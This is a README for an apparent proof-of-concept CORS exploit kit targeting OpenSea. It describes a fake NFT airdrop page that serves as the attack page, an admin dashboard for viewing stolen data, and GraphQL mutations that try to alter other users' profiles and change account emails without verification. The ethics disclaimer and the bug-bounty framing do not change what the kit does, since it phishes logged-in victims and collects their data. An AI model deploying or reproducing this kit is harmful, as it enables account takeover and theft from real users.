# OpenSea CORS Exploit PoC

## 🚀 Quick Start

### 1. Install Dependencies
```bash
npm install
```

### 2. Start Server
```bash
node server.js
```

### 3. Access Pages

| Page | URL | Description |
|------|-----|-------------|
| Attack Page | `/` | Fake NFT airdrop page |
| **IDOR Test** | `/test` | Test IDOR & Email vulnerabilities |
| Advanced Test | `/advanced` | Advanced CORS testing |
| Dashboard | `/admin` | View stolen data |

---

## 🔬 IDOR & Email Testing

### Access the test page:
```
http://localhost:3000/test
```

Or on your server:
```
https://your-server.com/test
```

### Test Steps:

1. **Check Authentication**
   - Click "Check Authentication Status"
   - Must show ✅ AUTHENTICATED

2. **Get Your Wallet**
   - Click "Get My Wallet Address"
   - Copy your wallet address

3. **Test IDOR**
   - Enter another user's wallet address
   - Click "Test IDOR"
   - Check if you can modify their profile

4. **Test Email Change**
   - Go to "Email Change Test" tab
   - Click "Attempt Email Change"
   - Check if verification is required

---

## 📋 What We're Testing

### IDOR (Insecure Direct Object Reference)
```graphql
mutation($address: Address!) {
    updateProfileSettings(
        address: $address        # Can we use ANY address?
        newSettings: { displayName: "Hacked" }
        target: WALLET
    ) { displayName }
}
```

**If successful:** Can modify ANY user's profile
**If failed:** Server validates ownership (secure)

### Email Change
```graphql
mutation($email: String!) {
    updateProfileSettings(
        newSettings: { email: $email }
        target: ACCOUNT
    ) { displayName }
}
```

**Questions to answer:**
- Does it require verification?
- Is old email notified?
- Can we bypass verification?

---

## ⚠️ Important Notes

1. **Must be logged into OpenSea** in same browser
2. **SameSite cookies** may block requests (see TROUBLESHOOTING.md)
3. **Test ethically** - only test your own accounts or with permission

---

## 📊 Results

After testing, check the "Results" tab to:
- View test summary
- Export results as JSON
- Copy results for bug bounty report
